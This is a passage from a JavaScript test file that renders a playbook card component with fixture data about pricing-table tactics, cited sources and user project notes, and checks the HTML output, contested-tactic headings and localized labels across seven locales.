        title: "Indie Podcast Episode 42",
        author: "Host",
        publisher: "Audio Feed",
        url: null,
        locator: "Episode 42, 18:10",
        evidence_level: "L4",
        origin: "official_doc",
        published_at: "2024-09-01",
        verified_at: "2026-12-20",
      },
      {
        ref: "R4",
        title: "Third-Party Pricing Study",
        author: "Analyst",
        publisher: "MarketPulse",
        url: "https://marketpulse.example/pricing-study",
        evidence_level: "L3",
        origin: "observed_external",
        published_at: "2023-08-01",
        verified_at: "2026-12-20",
      },
    ],
    conflicts: [
      {
        side_a: "Showing prices directly on cards increased annual checkout starts by 14%.",
        side_b: "Hiding card prices until click lifted top-of-funnel engagement on LeafNote Health.",
        side_a_quotes: [{ ref: "R2", text: "Putting prices on cards boosted annual checkout starts by 14%." }],
        side_b_quotes: [{ ref: "R1", text: "None of the three cards showed a price upfront." }],
        open_question: "Does upfront pricing outperform hidden pricing for recurring SaaS vs one-time guides?",
      },
    ],
    related: [],
    history: [{ at: "2026-12-20", action: "NEW", summary: "Initial save." }],
  };

  const myNotes = [
    {
      playbook_id: "local_pb_pricing-grid",
      playbook_scope: "private",
      project_id: "proj_acme",
      project_name: "Acme App",
      project_domain: "acme.example",
      step_notes: [
        {
          step_id: "s1",
          note: "Compare Starter, Pro, and Team around export volume and seats.",
          examples: [
            {
              kind: "snippet",
              label: "Acme tier headings",
              style: "prose",
              text: "Starter: solo exports\nPro: team workspace",
            },
          ],
        },
        {
          step_id: null,
          note: "Keep the annual toggle checked by default on the pricing modal.",
        },
        {
          step_id: "s99",
          note: "Orphaned step note falls back cleanly to playbook level.",
        },
      ],
      first_test: {
        experiment: "Test 3 rows on Acme App pricing page for 14 days.",
        pass_signal: "Checkout clicks rise by at least 15%.",
        kill_criteria: "Drop in paid conversion after 300 visitors.",
      },
      runs: [
        {
          date: "2026-12-18",
          outcome: "positive",
          summary: "Checkout clicks rose 19% in week one.",
          source_note: "Measured on Acme App Stripe checkout funnel.",
        },
      ],
      updated_at: "2026-12-20T00:00:00Z",
    },
    {
      playbook_id: "local_pb_pricing-grid",
      playbook_scope: "private",
      project_id: "proj_old",
      project_name: null,
      project_deleted: true,
      step_notes: [
        {
          step_id: "s2",
          note: "Archived experiment note from removed project.",
        },
      ],
      runs: [],
      updated_at: "2026-12-19T00:00:00Z",
    },
    {
      playbook_id: "local_pb_pricing-grid",
      playbook_scope: "private",
      project_id: "proj_beta",
      project_name: "Beta Studio",
      project_domain: null,
      step_notes: [
        {
          step_id: null,
          note: "Project without domain falls back to uppercase letter mark.",
        },
      ],
      runs: [],
      updated_at: "2026-12-18T00:00:00Z",
    },
  ];

  const htmlEn = renderToString(
    createElement(
      RendererProvider,
      {
        locale: "en",
        messages: DEFAULT_MESSAGES,
        faviconUrl: (host) => `https://icons.example/${host}.png`,
      },
      createElement(PlaybookCardView, {
        mode: "detail",
        playbook: {
          ...PLAYBOOK_SUMMARY,
          id: "local_pb_pricing-grid",
          slug: "pricing-grid",
          title: "Compare 3 plans in one table",
          summary: "Use a 3-plan grid to lift guide conversions.",
          knowledgeStatus: "contested",
        },
        detail: {
          content: v3Content,
          myNotes,
          examples: [],
        },
      }),
    ),
  );

  // 1. Proof row extracts year from ISO YYYY-MM `when` (2018 instead of 2018-01 or 2020 published_at) + origin label
  assert.match(htmlEn, /LeafNote Health<\/a><span class="qw-pb-case-meta" data-proof-meta="true">2018, Controlled test<\/span>/);
  // 2. Second proof row uses source `published_at` year (2025) + author_claim label
  assert.match(htmlEn, /PhotoChart App<\/a><span class="qw-pb-case-meta" data-proof-meta="true">2025, Author reported<\/span>/);
  // 3. Non-ISO `when` ("2024 Q3") stays verbatim, and offline non-URL source renders plain <strong> subject
  assert.match(htmlEn, /<strong class="qw-pb-case-name">Founder Interview<\/strong><span class="qw-pb-case-meta" data-proof-meta="true">2024 Q3, Official docs<\/span>/);
  // 3b. ISO YYYY-MM-DD `when` extracts year only (2023)
  assert.match(htmlEn, /MarketPulse Tracker<\/a><span class="qw-pb-case-meta" data-proof-meta="true">2023, Observed externally<\/span>/);
  // 4. Proof caveat sits right after the takeaway
  assert.match(htmlEn, /data-proof-caveat="true">None of the three product cards displayed a price on the comparison page\.<\/p>/);
  // 5. Proof link points to quote text fragment for text quotes, skips fragment for from_image quotes
  assert.match(htmlEn, /href="https:\/\/cases\.example\/leafnote-pricing#:~:text=Adding%20a%20clear%20comparison%20table,test%20across%20all%20three%20guides\."/);
  const photoRowSlice = htmlEn.slice(htmlEn.indexOf('data-proof-outcome="mixed"'), htmlEn.indexOf('data-proof-outcome="reference"'));
  assert.match(photoRowSlice, /href="https:\/\/notes\.example\/thread#chart"[^>]*>PhotoChart App<\/a>/);
  assert.equal(photoRowSlice.includes(":~:text="), false, "from_image quote must not attach text fragment");
  // 6. Quote disclosure toggles are intentionally hidden on the rendered page while proof title #:~:text= links remain active
  assert.equal(htmlEn.includes("data-quotes-toggle"), false);
  assert.equal(htmlEn.includes("qw-pb-quotes"), false);
  // 7. Contested tactic rewrites page headings, hides Time to results, and moves conflicts ahead of why/examples/steps
  assert.match(htmlEn, /data-fact="best-for"><dt>Context<\/dt>/);
  assert.equal(htmlEn.includes('data-fact="time"'), false, "contested tactic must hide Time to results");
  assert.match(htmlEn, /data-section-kind="conflicts"[\s\S]*Contested tactic: conflicting results[\s\S]*data-conflict-side="a"[\s\S]*Showing prices directly on cards[\s\S]*data-conflict-side="b"[\s\S]*Hiding card prices until click[\s\S]*data-conflict-question="true"[\s\S]*Open question/);
  assert.ok(
    htmlEn.indexOf('data-section-kind="conflicts"') < htmlEn.indexOf('data-section-kind="why"'),
    "contested tactic places conflicts section before why section",
  );
  assert.match(htmlEn, /data-section-kind="why"><h2[^>]*>Why proponents use it<\/h2>/);
  assert.match(htmlEn, /data-section-kind="examples"><h2[^>]*>Reported cases<\/h2>/);
  assert.match(htmlEn, /data-section-kind="how-to"><h2[^>]*>Steps used by proponents \(unverified\)<\/h2>/);
  assert.equal(htmlEn.includes(">Why it works<"), false);
  assert.equal(htmlEn.includes(">Best for<"), false);
  assert.equal(htmlEn.includes("\u2014"), false, "rendered contested EN must not contain em-dash");
  // 8. my_notes renders step notes inside matching step with project favicon mark, letter fallback, and no logo for deleted project
  const stepOneSlice = htmlEn.slice(htmlEn.indexOf('data-step-id="s1"'), htmlEn.indexOf('data-step-id="s2"'));
  assert.match(stepOneSlice, /data-my-note="step"[^>]*data-project-id="proj_acme"/);
  assert.match(stepOneSlice, /class="qw-pb-my-note-label"[\s\S]*data-project-logo="favicon"[\s\S]*acme\.example[\s\S]*<span>Acme App<\/span>/);
  assert.equal(stepOneSlice.includes("For Acme App"), false);
  assert.match(stepOneSlice, /Compare Starter, Pro, and Team/);
  assert.match(stepOneSlice, /Acme tier headings/);
  const stepTwoSlice = htmlEn.slice(htmlEn.indexOf('data-step-id="s2"'), htmlEn.indexOf('data-section-kind="my-notes"'));
  assert.match(stepTwoSlice, /data-project-deleted="true"[\s\S]*Deleted project[\s\S]*Archived experiment note/);
  assert.equal(stepTwoSlice.includes("data-project-logo"), false, "deleted project note must not show project logo");
  const myNotesSection = htmlEn.slice(htmlEn.indexOf('data-section-kind="my-notes"'), htmlEn.indexOf('data-section-kind="first-test"'));
  assert.match(myNotesSection, /Keep the annual toggle checked by default/);
  assert.match(myNotesSection, /Orphaned step note falls back cleanly/);
  assert.match(myNotesSection, /data-project-logo="letter"[^>]*>B<\/span><span>Beta Studio<\/span>/);
  // 9. my_notes first_test and runs (with project logo and labeled source_note) render cleanly
  assert.match(htmlEn, /data-section-kind="first-test"[\s\S]*data-project-logo="favicon"[\s\S]*<span>Acme App<\/span>[\s\S]*Test 3 rows on Acme App/);
  assert.match(htmlEn, /data-section-kind="my-runs"[\s\S]*data-project-logo="favicon"[\s\S]*<span>Acme App<\/span>[\s\S]*Checkout clicks rose 19%[\s\S]*Source: Measured on Acme App Stripe checkout funnel\./);
  // 9b. Active (non-contested) tactic keeps standard Best for / Time to results / Why it works / Steps and places conflicts after examples
  const htmlActiveEn = renderToString(
    createElement(
      RendererProvider,
      { locale: "en", messages: DEFAULT_MESSAGES },
      createElement(PlaybookCardView, {
        mode: "detail",
        playbook: {
          ...PLAYBOOK_SUMMARY,
          id: "local_pb_pricing-grid",
          slug: "pricing-grid",
          title: "Compare 3 plans in one table",
          summary: "Use a 3-plan grid to lift guide conversions.",
          knowledgeStatus: "active",
        },
        detail: {
          content: { ...v3Content, knowledge_status: "active" },
          myNotes,
          examples: [],
        },
      }),
    ),
  );
  assert.match(htmlActiveEn, /data-fact="best-for"><dt>Best for<\/dt>/);
  assert.match(htmlActiveEn, /data-fact="time"><dt>Time to results<\/dt>/);
  assert.match(htmlActiveEn, /data-section-kind="why"><h2[^>]*>Why it works<\/h2>/);
  assert.match(htmlActiveEn, /data-section-kind="examples"><h2[^>]*>Real examples<\/h2>/);
  assert.match(htmlActiveEn, /data-section-kind="conflicts"><h2[^>]*>Conflicting results<\/h2>/);
  assert.match(htmlActiveEn, /data-section-kind="how-to"><h2[^>]*>Steps<\/h2>/);
  assert.ok(
    htmlActiveEn.indexOf('data-section-kind="examples"') < htmlActiveEn.indexOf('data-section-kind="conflicts"'),
    "active tactic keeps conflicts after examples",
  );
  // 10. Never shows skip_if or dismissive boilerplate
  const plainEn = visibleText(htmlEn);
  assert.equal(plainEn.includes("Single flat-price products"), false);
  assert.equal(/no evidence|for reference only/i.test(plainEn), false);

  // Verify all 7 supported locales render cleanly without missing keys, raw placeholders, or em-dashes
  for (const locale of SUPPORTED_LOCALES) {
    const locMessages = getLocaleMessages(locale);
    const htmlLoc = renderToString(
      createElement(
        RendererProvider,
        { locale, messages: locMessages },
        createElement(PlaybookCardView, {
          mode: "detail",
          playbook: {
            ...PLAYBOOK_SUMMARY,
            id: "local_pb_pricing-grid",
            slug: "pricing-grid",
            title: "Compare 3 plans",
            summary: "Summary",
          },
          detail: { content: v3Content, myNotes, examples: [] },
        }),
      ),
    );
    assert.equal(htmlLoc.includes("workspace.playbooks."), false, `${locale} leaked raw message key`);
    assert.equal(htmlLoc.includes("{project}"), false, `${locale} leaked {project}`);
    assert.equal(htmlLoc.includes("{year}"), false, `${locale} leaked {year}`);
    assert.equal(htmlLoc.includes("{source}"), false, `${locale} leaked {source}`);
    assert.equal(htmlLoc.includes("\u2014"), false, `${locale} leaked em-dash`);
    assert.equal(htmlLoc.includes("data-quotes-toggle"), false, `${locale} must not render quote disclosure toggle`);
    assert.ok(htmlLoc.includes(locMessages["workspace.playbooks.proof.origin.controlled_test"]), `${locale} missing controlled_test label`);
    assert.ok(htmlLoc.includes(locMessages["workspace.playbooks.proof.origin.observed_external"]), `${locale} missing observed_external label`);
    assert.ok(htmlLoc.includes(locMessages["workspace.playbooks.contested.context"]), `${locale} missing contested context label`);
    assert.ok(htmlLoc.includes(locMessages["workspace.playbooks.contested.secConflictsTactic"]), `${locale} missing contested conflicts heading`);
    assert.ok(htmlLoc.includes(locMessages["workspace.playbooks.contested.secWhy"]), `${locale} missing contested why heading`);
    assert.ok(htmlLoc.includes(locMessages["workspace.playbooks.contested.secExamples"]), `${locale} missing contested examples heading`);
    assert.ok(htmlLoc.includes(locMessages["workspace.playbooks.contested.secHowTo"]), `${locale} missing contested steps heading`);
    assert.ok(htmlLoc.includes(locMessages["workspace.playbooks.myNotes.deletedProject"]), `${locale} missing deleted project label`);
    if (locale === "zh-Hans") {
      assert.match(htmlLoc, /2018 \u5e74/);
      assert.match(htmlLoc, /2023 \u5e74/);
      assert.match(htmlLoc, /2024 Q3/);
      assert.match(htmlLoc, /\u7b2c\u4e09\u65b9\u89c2\u5bdf/);
      assert.match(htmlLoc, /\u8be5\u6253\u6cd5\u5f53\u524d\u6709\u4e89\u8bae\uff0c\u5f85\u9a8c\u8bc1/);
      assert.match(htmlLoc, /\u6d89\u53ca\u573a\u666f/);
      assert.match(htmlLoc, /\u652f\u6301\u65b9\u7684\u903b\u8f91/);
      assert.match(htmlLoc, /\u539f\u505a\u6cd5\u6b65\u9aa4\uff08\u4f9b\u6d4b\u8bd5\u53c2\u8003\uff09/);
      assert.match(htmlLoc, /\u6765\u6e90\uff1aMeasured on Acme App Stripe checkout funnel\./);
      assert.equal(htmlLoc.includes("2018-01"), false);
      assert.equal(htmlLoc.includes("2023-07-19"), false);
    }
    if (locale === "zh-Hant") {
      assert.match(htmlLoc, /\u7b2c\u4e09\u65b9\u89c0\u5bdf/);
      assert.match(htmlLoc, /\u9019\u9805\u6253\u6cd5\u76ee\u524d\u6709\u722d\u8b70\uff0c\u5f85\u9a57\u8b49/);
      assert.match(htmlLoc, /\u4f86\u6e90\uff1aMeasured on Acme App Stripe checkout funnel\./);
    }

    // Active playbook conflicts heading must not repeat sideB label in Chinese
    if (locale === "zh-Hans" || locale === "zh-Hant") {
      assert.notEqual(
        locMessages["workspace.playbooks.secConflicts"],
        locMessages["workspace.playbooks.conflicts.sideB"],
        `${locale} secConflicts heading must differ from conflicts.sideB`,
      );
    }

    // Contested claim_check (even with verdict="contradicted") uses non-conclusive headings across all 7 locales
    const contestedClaimHtml = renderToString(
      createElement(
        RendererProvider,
        { locale, messages: locMessages },
        createElement(PlaybookCardView, {
          mode: "detail",
          playbook: {
            ...PLAYBOOK_SUMMARY,
            id: "local_pb_contested-claim",
            slug: "contested-claim",
            title: "Trial cards always lift revenue",
            summary: "Results vary by billing cadence.",
            entryKind: "claim_check",
            knowledgeStatus: "contested",
          },
          detail: {
            content: {
              entry_kind: "claim_check",
              knowledge_status: "contested",
              evidence_level: "L2",
              tags: ["pricing_packaging"],
              claim_verdict: {
                statement: "Requiring a card upfront always raises trial revenue.",
                verdict: "contradicted",
                reasoning: "Results split sharply between self-serve tools and enterprise trials.",
                exceptions: "High-intent annual plans sometimes convert better with upfront cards.",
              },
              proof: [v3Content.proof[0]],
              conflicts: v3Content.conflicts,
              sources: v3Content.sources,
              history: v3Content.history,
            },
            examples: [],
          },
        }),
      ),
    );
    assert.equal(contestedClaimHtml.includes("workspace.playbooks."), false, `${locale} contested claim leaked key`);
    assert.equal(contestedClaimHtml.includes("\u2014"), false, `${locale} contested claim leaked em-dash`);
    assert.ok(contestedClaimHtml.includes(locMessages["workspace.playbooks.facts.claim"]), `${locale} contested claim missing neutral claim label`);
    assert.equal(contestedClaimHtml.includes(locMessages["workspace.playbooks.facts.myth"]), false, `${locale} contested claim must not use myth label`);
    assert.ok(contestedClaimHtml.includes(locMessages["workspace.playbooks.contested.claimSummary"]), `${locale} contested claim missing claimSummary`);
    assert.equal(contestedClaimHtml.includes(locMessages["workspace.playbooks.facts.reality"]), false, `${locale} contested claim must not use reality label`);
    assert.ok(contestedClaimHtml.includes(locMessages["workspace.playbooks.contested.secConflictsClaim"]), `${locale} contested claim missing contested conflicts heading`);
    assert.ok(contestedClaimHtml.includes(locMessages["workspace.playbooks.contested.secClaimEvidence"]), `${locale} contested claim missing contested evidence heading`);
    assert.ok(contestedClaimHtml.includes(locMessages["workspace.playbooks.contested.secExceptions"]), `${locale} contested claim missing contested exceptions heading`);
    assert.ok(
      contestedClaimHtml.indexOf('data-section-kind="conflicts"') <
        contestedClaimHtml.indexOf('data-section-kind="claim-evidence"'),
      `${locale} contested claim places conflicts before evidence`,
    );
  }
});

test("PlaybookCardView renders proof data_sources distinctly from cited external sources across all 7 locales", () => {
  const allDataSourceTokens = [
    "live_traffic_lookup",
    "graph_traffic",
    "leaderboard",
    "site_research",
    "official_report",
    "site_diffs",
    "public_playbook_stats",
  ];
  const content = buildStructuredPlaybookContent({
    proof: [
      {
        subject: "PulseNote",
        host: "pulsenote.example",
        outcome: "positive",
        metric: "180K monthly visits",
        takeaway: "Founder described an in-app referral loop on a podcast; current traffic reaches 180K monthly visits.",
        quotes: [{ ref: "R1", text: "Referrals grew to 35% of new sign-ups once the prompt sat inside the editor." }],
        verified_at: "2026-12-20",
        data_sources: ["live_traffic_lookup", "live_traffic_lookup", "unknown_token"],
      },
      {
        subject: "BoardWave",
        host: "boardwave.example",
        outcome: "reference",
        metric: "3 consecutive board appearances",
        takeaway: "Tracked directly in Quiet Winners across traffic, research, reports, site changes, and playbook stats.",
        data_sources: allDataSourceTokens.slice(1),
      },
      {
        subject: "QuoteOnly",
        host: "quoteonly.example",
        outcome: "mixed",
        takeaway: "Only backed by an external article quote with no extra data sources.",
        quotes: [{ ref: "R2", text: "Switching to annual defaults lowered trial starts by 6%." }],
      },
    ],
    sources: [
      {
        ref: "R1",
        title: "Builder Podcast Episode 19",
        author: "Alex Host",
        publisher: "Indie Audio",
        url: "https://audio.example/ep19",
        evidence_level: "L4",
        origin: "author_claim",
        published_at: "2025-04-10",
        verified_at: "2026-12-20",
      },
      {
        ref: "R2",
        title: "Annual Billing Retrospective",
        author: "Sam Writer",
        publisher: "Growth Notes",
        url: "https://notes.example/annual",
        evidence_level: "L3",
        origin: "first_party_internal",
        published_at: "2025-08-01",
        verified_at: "2026-12-20",
      },
    ],
  });

  const htmlEn = renderPlaybook({
    playbook: PLAYBOOK_SUMMARY,
    detail: { content, examples: [] },
  });
  const firstRow = htmlEn.slice(htmlEn.indexOf('data-proof-outcome="positive"'), htmlEn.indexOf('data-proof-outcome="reference"'));
  const secondRow = htmlEn.slice(htmlEn.indexOf('data-proof-outcome="reference"'), htmlEn.indexOf('data-proof-outcome="mixed"'));
  const thirdRow = htmlEn.slice(htmlEn.indexOf('data-proof-outcome="mixed"'), htmlEn.indexOf('data-section-kind="comparison"'));

  // Row 1 cites an external podcast AND supplements with live_traffic_lookup (deduped, unknown token dropped).
  assert.match(
    firstRow,
    /data-proof-data-sources="live_traffic_lookup"[\s\S]*Additional data from Quiet Winners: Traffic checker \(Dec 20, 2026\)/,
  );
  // Row 2 has no external source and renders pure Quiet Winners attribution for all remaining source kinds.
  assert.match(
    secondRow,
    /data-proof-data-sources="graph_traffic,leaderboard,site_research,official_report,site_diffs,public_playbook_stats"[\s\S]*Data from Quiet Winners: Traffic history, Rising sites, Site research, Official report, Observed site changes, Playbook stats/,
  );
  // Row 3 has no data_sources and renders no attribution line.
  assert.equal(thirdRow.includes("data-proof-data-sources"), false);

  for (const locale of SUPPORTED_LOCALES) {
    const locMessages = getLocaleMessages(locale);
    const htmlLoc = renderToString(
      createElement(
        RendererProvider,
        { locale, messages: locMessages },
        createElement(PlaybookCardView, {
          mode: "detail",
          playbook: PLAYBOOK_SUMMARY,
          detail: { content, examples: [] },
        }),
      ),
    );
    assert.equal(htmlLoc.includes("workspace.playbooks."), false, `${locale} leaked message key`);
    assert.equal(htmlLoc.includes("{sources}"), false, `${locale} leaked {sources}`);
    assert.equal(htmlLoc.includes("{date}"), false, `${locale} leaked {date}`);
    assert.equal(htmlLoc.includes("\u2014"), false, `${locale} leaked em-dash`);
    assert.equal(htmlLoc.includes("\u00b7"), false, `${locale} leaked middle dot`);
    for (const token of allDataSourceTokens) {
      const label = locMessages[`workspace.playbooks.proof.dataSource.${token}`];
      assert.ok(label && label.trim().length > 0, `${locale} missing label for ${token}`);
      assert.ok(htmlLoc.includes(label), `${locale} did not render label "${label}" for ${token}`);
      assert.equal(visibleText(htmlLoc).includes(token), false, `${locale} leaked raw enum ${token}`);
    }
    if (locale === "zh-Hans") {
      assert.match(htmlLoc, /\u8865\u5145\u6570\u636e\u6765\u81ea Quiet Winners\uff1a\u6d41\u91cf\u67e5\u8be2/);
      assert.match(htmlLoc, /\u6570\u636e\u6765\u81ea Quiet Winners\uff1a\u6d41\u91cf\u5386\u53f2\u3001\u9ed1\u9a6c\u699c\u5355\u3001\u7f51\u7ad9\u7814\u7a76/);
    }
    if (locale === "zh-Hant") {
      assert.match(htmlLoc, /\u88dc\u5145\u8cc7\u6599\u4f86\u81ea Quiet Winners\uff1a\u6d41\u91cf\u67e5\u8a62/);
      assert.match(htmlLoc, /\u8cc7\u6599\u4f86\u81ea Quiet Winners\uff1a\u6d41\u91cf\u6b77\u53f2\u3001\u9ed1\u99ac\u699c\u55ae\u3001\u7db2\u7ad9\u7814\u7a76/);
    }
    if (locale === "ja") {
      assert.equal(locMessages["workspace.playbooks.proof.dataSource.leaderboard"], "\u6210\u9577\u30b5\u30a4\u30c8");
    }
    if (locale === "ko") {
      assert.equal(locMessages["workspace.playbooks.proof.dataSource.leaderboard"], "\uae09\uc131\uc7a5 \uc0ac\uc774\ud2b8");
    }
    if (locale === "es") {
      assert.equal(locMessages["workspace.playbooks.proof.dataSource.leaderboard"], "Sitios en alza");
    }
    if (locale === "pt-BR") {
      assert.equal(locMessages["workspace.playbooks.proof.dataSource.leaderboard"], "Sites em alta");
    }
  }
});
